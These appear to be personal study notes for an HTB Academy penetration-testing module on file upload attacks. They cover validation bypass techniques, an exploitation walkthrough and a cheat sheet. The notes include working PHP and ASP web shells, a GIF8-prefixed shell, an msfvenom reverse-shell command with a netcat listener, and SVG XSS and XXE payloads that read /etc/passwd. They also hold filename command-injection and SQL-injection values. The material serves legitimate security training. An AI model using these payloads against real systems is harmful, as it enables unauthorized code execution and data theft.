---
title: "File Upload Attacks"
description: "CPTS field notes for HTB Academy module 21, File Upload Attacks: condensed concepts, exact commands and a cheat sheet."
---

## Overview
Covers exploiting file upload functionality end-to-end: identifying the back-end language, uploading a web shell for direct RCE when validation is absent or weak, and the many bypass techniques for client-side checks, extension blacklists/whitelists, and content-type/MIME-type validation. Also covers what's exploitable even when uploads are restricted to seemingly-safe types (XSS/XXE/SSRF/DoS via HTML/SVG/XML/ZIP/image files), other upload-adjacent attacks (filename injection, upload-directory disclosure, Windows-specific tricks), and closes with a full defender-side prevention section.

## Key Concepts
- **Risk framing**: file upload vulnerabilities are among the most common web/mobile vulnerability classes (per CVE data) and are frequently scored High/Critical: the worst case is an *unauthenticated arbitrary file upload*, essentially one step from full RCE.
- **Absent validation**: when no filtering exists at all, a basic hello-world test file (`<?php echo "Hello HTB";?>`) confirms both that upload succeeds and that the back-end executes it (vs. echoing raw source, which would mean no execution). First step is always identifying the back-end language/framework: via URL extension probing (visit `/index.php`, `/index.asp`, etc. to see which resolves), the Wappalyzer browser extension, or a web vulnerability scanner; since a web shell must be written in the same language the server executes.
- **Web shell vs reverse shell**: a web shell (`system($_REQUEST['cmd'])`) executes one command per HTTP request via a GET/POST param: simple, works even through restrictive egress firewalls, but clunky (use `Ctrl+U`/source-view in-browser to avoid HTML-rendering artifacts in command output). A reverse shell (pentestmonkey script, or `msfvenom -p php/reverse_php ...`) gives a full interactive session and is preferred when outgoing connections aren't blocked; but may fail if the server disables needed functions or a firewall blocks the callback, in which case fall back to a web shell.
- **Client-side validation is not a security control**: JS-based extension/size checks run entirely in the browser's DOM and can be bypassed two ways: (1) intercept the raw upload request with Burp and simply change the filename/content/Content-Type directly, bypassing the JS entirely, or (2) use the Page Inspector (`Ctrl+Shift+C`) to find the `onchange`-bound validation function (`Ctrl+Shift+K` console to inspect it) and delete it from the DOM (temporary, doesn't survive refresh, but sufficient to get the one malicious upload through).
- **Blacklist bypass**: a back-end blacklist (`array('php','php7','phps')`) is rarely comprehensive: fuzz with Burp Intruder against a PHP-extensions wordlist (PayloadsAllTheThings/SecLists) to discover which extensions are NOT blocked, then test the surviving ones for actual PHP execution (e.g. `.phtml` is commonly still handled as PHP by Apache). Blacklist checks are also often case-sensitive and only test lowercase; `shell.pHp` can bypass on Windows servers (case-insensitive filesystem) where the extension still executes regardless of case.
- **Whitelist bypass: Double Extension**: a regex like `preg_match('^.*\.(jpg|jpeg|png|gif)', $fileName)` without an anchored `$` only checks that the extension appears *somewhere* in the name, not that it's the final one; `shell.jpg.php` passes the test while still being served/executed as PHP.
- **Whitelist bypass: Reverse Double Extension**: even a *strict* whitelist regex (`^.*\.(jpg|jpeg|png|gif)$`, properly anchored) can be defeated if the web server's own handler config is the weak link; e.g. an Apache `<FilesMatch ".+\.ph(ar|p|tml)">` directive (missing its own trailing `$`) will execute ANY filename containing `.php` as PHP, so `shell.php.jpg` passes the app's strict whitelist AND still executes via the misconfigured handler. This is a server-config vulnerability, not an app-code one.
- **Whitelist bypass: Character Injection**: inject characters before/after the extension (`%20`, `%0a`, `%00`, `%0d0a`, `/`, `.\`, `.`, `…`, `:`) to make the app and the OS/filesystem disagree about where the filename actually ends. `shell.php%00.jpg` truncates to `shell.php` on PHP ≤5.X (null byte ends the C-string early); `shell.aspx:.jpg` on Windows writes as `shell.aspx` (NTFS Alternate Data Stream colon syntax). A bash loop generating all extension × injection-character × position permutations (see Tools & Commands) turns this into a fuzzable wordlist.
- **Type Filters: Content-Type header**: the browser sets `Content-Type` per-file based on extension; purely client-controlled, so intercept and change it (e.g. to `image/jpg`) regardless of actual content. Note a multipart upload request has TWO Content-Type headers (overall request + per-file); usually the per-file one matters, but if content is sent as raw POST data only the main header may exist.
- **Type Filters: MIME-Type / magic bytes**: more robust server-side check; functions like PHP's `mime_content_type()` inspect the file's actual leading bytes (file signature), independent of filename/header. `GIF8` is the easiest signature to fake since it's plain ASCII (vs binary magic bytes for most other formats); prepending it to a PHP payload (`echo 'GIF8<?php system($_GET["cmd"]); ?>' > shell.php`) satisfies MIME checks while the interpreter still executes the trailing PHP, with `GIF8` showing up harmlessly as leading plaintext in command output. Robust filters combine multiple checks (extension + Content-Type + MIME); try mismatched combinations (allowed MIME + disallowed extension, etc.) to find the weakest-validated one.
- **Limited uploads are still attack surface** even when direct RCE is blocked:
  - **XSS**: HTML file uploads can carry `<script>` directly; image metadata fields (EXIF `Comment`/`Artist` via `exiftool`) can carry a payload if the app displays metadata; SVG is XML-based and its `<script>` tags execute when rendered by the browser.
  - **XXE/SSRF**: SVG/XML (and XML-based document formats, PDF, DOCX, PPTX) can embed `<!ENTITY xxe SYSTEM "file:///etc/passwd">` for local file read, or `php://filter/convert.base64-encode/resource=index.php` for PHP source disclosure (reveals upload directories, naming schemes, more injection points): or an internal URL for SSRF.
  - **DoS**: decompression bombs (nested ZIPs expanding to petabytes) if the app auto-extracts archives; pixel-flood attacks (a tiny JPG/PNG with compression metadata lying about image dimensions, e.g. claiming 0xffff × 0xffff / ~4 gigapixels) that exhaust memory on render; oversized file uploads if no size limit exists; directory-traversal in the upload path itself.
- **Other Upload Attacks**:
  - **Filename injection**: a filename like `file$(whoami).jpg`/`` file`whoami`.jpg ``/`file.jpg||whoami` can trigger command injection if the server later moves/processes the file via a shell command; an XSS payload as the filename executes if the filename is ever displayed back to a user; an SQLi payload (`file';select+sleep(5);--.jpg`) can trigger if the filename is used unsanitized in a query.
  - **Upload directory disclosure**: if the upload path isn't revealed directly, fuzz for it, chain LFI/XXE to read source and find it, or force a server error (duplicate filename, simultaneous identical requests, an overly long filename ~5000 chars): error messages often leak the directory path.
  - **Windows-specific**: reserved characters (`| < > * ?`) in an unsanitized/unquoted filename can reference unintended files and trigger disclosure errors; Windows reserved device names (`CON`, `COM1`, `LPT1`, `NUL`) as a filename can cause a write failure/error; the legacy 8.3 short-filename convention (`HAC~1.TXT` referring to the first file starting with `HAC`) can be abused to overwrite or reference existing files that don't match by their literal long name (e.g. `WEB~1.CON` to target `web.config`).
  - **Advanced**: any automatic post-upload processing (video encoding, compression, renaming) run by an outdated/vulnerable library is itself an attack surface: e.g. the known ffmpeg AVI-upload XXE vulnerability; these require deeper library-specific research (bug bounty write-ups are a good source).

## Tools & Commands
Official module cheatsheet, extended with commands demonstrated across all 11 sections:

### Web Shells

```
<?php echo file_get_contents('/etc/passwd'); ?>                       # basic PHP file read
<?php system('hostname'); ?>                                          # basic PHP command execution
<?php system($_REQUEST['cmd']); ?>                                     # basic PHP web shell (GET or POST "cmd" param)
<% eval request('cmd') %>                                             # basic ASP web shell
msfvenom -p php/reverse_php LHOST=OUR_IP LPORT=OUR_PORT -f raw > reverse.php   # generate a PHP reverse shell payload
nc -lvnp OUR_PORT                                                      # listener to catch the reverse shell
# Reference shell collections:
# phpbash (interactive PHP web shell):        https://github.com/Arrexel/phpbash
# pentestmonkey PHP reverse shell:             https://github.com/pentestmonkey/php-reverse-shell
# SecLists Web-Shells collection:              https://github.com/danielmiessler/SecLists/tree/master/Web-Shells
# (PwnBox location: /opt/useful/seclists/Web-Shells)
```

### Identifying Web Framework

```
# Visit /index.php, /index.asp, /index.aspx etc. and see which resolves to the same page
# Or use the Wappalyzer browser extension to fingerprint server/language/OS
```

### Client-Side Bypass

```
# CTRL+SHIFT+C -- open page inspector to find/disable client-side JS validation (e.g. delete the onchange="checkFile(this)" handler)
# CTRL+SHIFT+K -- open browser console to inspect a validation function's source (type its name)
# Or: intercept the raw upload request with Burp and edit filename/content/Content-Type directly
```

### Blacklist Bypass

```
shell.phtml                                                             # uncommon but still-executable PHP extension (often still PHP-handled by Apache)
shell.pHp                                                               # case manipulation against a case-sensitive blacklist (works on Windows, case-insensitive FS)
# Fuzz surviving extensions: Burp Intruder on the filename extension, using a PHP-extensions wordlist, un-tick URL-encoding for the dot
# Reference extension lists:
# PHP extensions:  https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Upload%20Insecure%20Files/Extension%20PHP/extensions.lst
# ASP extensions:  https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files/Extension%20ASP
# Web extensions:  https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-extensions.txt
```

### Whitelist Bypass

```
shell.jpg.php                                                           # double extension (unanchored regex only checks "contains")
shell.php.jpg                                                           # reverse double extension (exploits a misconfigured Apache FilesMatch handler lacking its own trailing $)

# Character-injection permutation generator (bash):
for char in '%20' '%0a' '%00' '%0d0a' '/' '.\\' '.' '…' ':'; do
    for ext in '.php' '.phps'; do
        echo "shell$char$ext.jpg" >> wordlist.txt
        echo "shell$ext$char.jpg" >> wordlist.txt
        echo "shell.jpg$char$ext" >> wordlist.txt
        echo "shell.jpg$ext$char" >> wordlist.txt
    done
done
# shell.php%00.jpg       -- null byte truncation (PHP <= 5.X)
# shell.aspx:.jpg        -- Windows ADS colon trick, writes as shell.aspx
```

### Content-Type / MIME-Type Bypass

```
wget https://raw.githubusercontent.com/danielmiessler/SecLists/refs/heads/master/Discovery/Web-Content/web-all-content-types.txt
cat web-all-content-types.txt | grep 'image/' > image-content-types.txt           # narrow Content-Type wordlist to the allowed category
echo "GIF8" > text.jpg && file text.jpg                                 # confirm MIME re-detection via magic bytes (text.jpg: GIF image data)
# Lie in the Content-Type header (e.g. claim image/jpg while uploading PHP) -- note TWO Content-Type headers may exist in a multipart request
echo 'GIF8<?php system($_GET["cmd"]); ?>' > shell.php                    # prepend GIF8 magic bytes to bypass MIME check while still executing as PHP
# Reference lists:
# Content-Types:    https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-all-content-types.txt
# File signatures:  https://en.wikipedia.org/wiki/List_of_file_signatures
```

### Limited-Upload Attacks

```
exiftool -Comment=' "><img src=1 onerror=alert(window.origin)>' HTB.jpg  # inject XSS into EXIF metadata (triggers if app displays it)

# SVG XSS payload:
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" version="1.1" width="1" height="1">
    <script type="text/javascript">alert(window.origin);</script>
</svg>

# SVG XXE - local file read:
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg>&xxe;</svg>

# SVG XXE - PHP source disclosure:
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php"> ]>
<svg>&xxe;</svg>
```

## Limited-Upload Attack Mapping (when direct RCE isn't possible)
| Potential Attack | File Types to Try |
|---|---|
| XSS | HTML, JS, SVG, GIF |
| XXE / SSRF | XML, SVG, PDF, PPT, DOC |
| DoS | ZIP, JPG, PNG |

## Enumeration
Identify the back-end language/framework first (URL extension probing or Wappalyzer), then identify the upload form's actual validation layer by layer: check client-side JS, submit a baseline hello-world file and observe server response/behavior, then probe with blacklist/whitelist/content-type/MIME bypass candidates one at a time (fuzzing with Burp Intruder) to map exactly what's enforced.

## Exploitation / Technique Walkthrough
1. Identify the back-end language; try uploading a plain web-shell-extension file first (many targets have zero real validation, confirm via a hello-world echo test).
2. If client-side only, bypass via Burp request edit or deleting the JS validation function in DevTools.
3. If blacklisted, fuzz for non-blocked extensions (`.phtml` etc.) or try case manipulation.
4. If whitelist-only, try double extension (`shell.jpg.php`), then reverse double extension (`shell.php.jpg`, relies on server misconfig) if the regex is strictly anchored, then character-injection permutations as a last resort.
5. If content-type/MIME checked, spoof the Content-Type header and/or prepend valid magic bytes (`GIF8` easiest); combine mismatched methods against stacked filters.
6. Once uploaded, locate the file (response/common upload paths/directory disclosure techniques) and trigger it via direct HTTP request to execute the embedded code.
7. No RCE path works? Fall back to the limited-upload attack mapping (XSS/XXE/SSRF/DoS) for lower-severity but still reportable findings, or consider filename-injection/Windows-specific tricks.

## Privilege Escalation Notes
A successful web shell/reverse shell upload lands a web-server-user shell (e.g. `www-data`); proceed to **Linux Privilege Escalation** (25) / **Windows Privilege Escalation** (26) from there.

## Cheat Sheet / Quick Reference
- Always check client-side validation first: fastest possible bypass (Burp edit or DevTools JS removal).
- `shell.phtml` / `shell.pHp` for blacklist bypass; `shell.jpg.php` (double) / `shell.php.jpg` (reverse double, server-misconfig-dependent) for whitelist bypass.
- Prepend valid magic bytes (e.g. `GIF8`) when the server checks file signatures, not just the extension/content-type.
- `file <filename>` on Linux is a quick local way to test whether your crafted magic bytes actually fool MIME detection before uploading.
- No RCE possible? Check whether the accepted file types open an XSS/XXE/SSRF/DoS angle instead: SVG is especially versatile (XSS AND XXE/SSRF both).
- Forcing a server error (duplicate filename, oversized filename) is a reliable way to leak the hidden uploads directory path.

## Related HTB Machines / Labs
- Module's own Skills Assessment: e-commerce web app pentest focused specifically on upload forms, combining multiple bypass layers (extension + content-type + magic bytes) against a hardened upload form.

## Gotchas & Lessons Learned
- A successfully uploaded shell is useless if you can't find/reach its stored path: check the upload response, common upload directories, or any path disclosure before assuming the bypass failed.
- Some servers re-process/re-encode uploaded images (stripping embedded PHP): if a magic-byte-based shell doesn't execute, check whether the file was actually re-saved/transformed server-side.
- A whitelist regex missing its anchoring `$` only checks "contains," not "ends with": don't assume whitelisting alone is safe; check exactly how the regex is written if source is available.
- Reverse double extension bypass isn't an app bug at all: it's a web-server handler misconfiguration (e.g. Apache `FilesMatch` without `$`); worth calling out separately in a report since the fix is server config, not app code.
- A blacklist test matching case-sensitively is a common oversight: always try case variation (`.pHp`) against Windows targets specifically, since the filesystem there is case-insensitive at execution time.
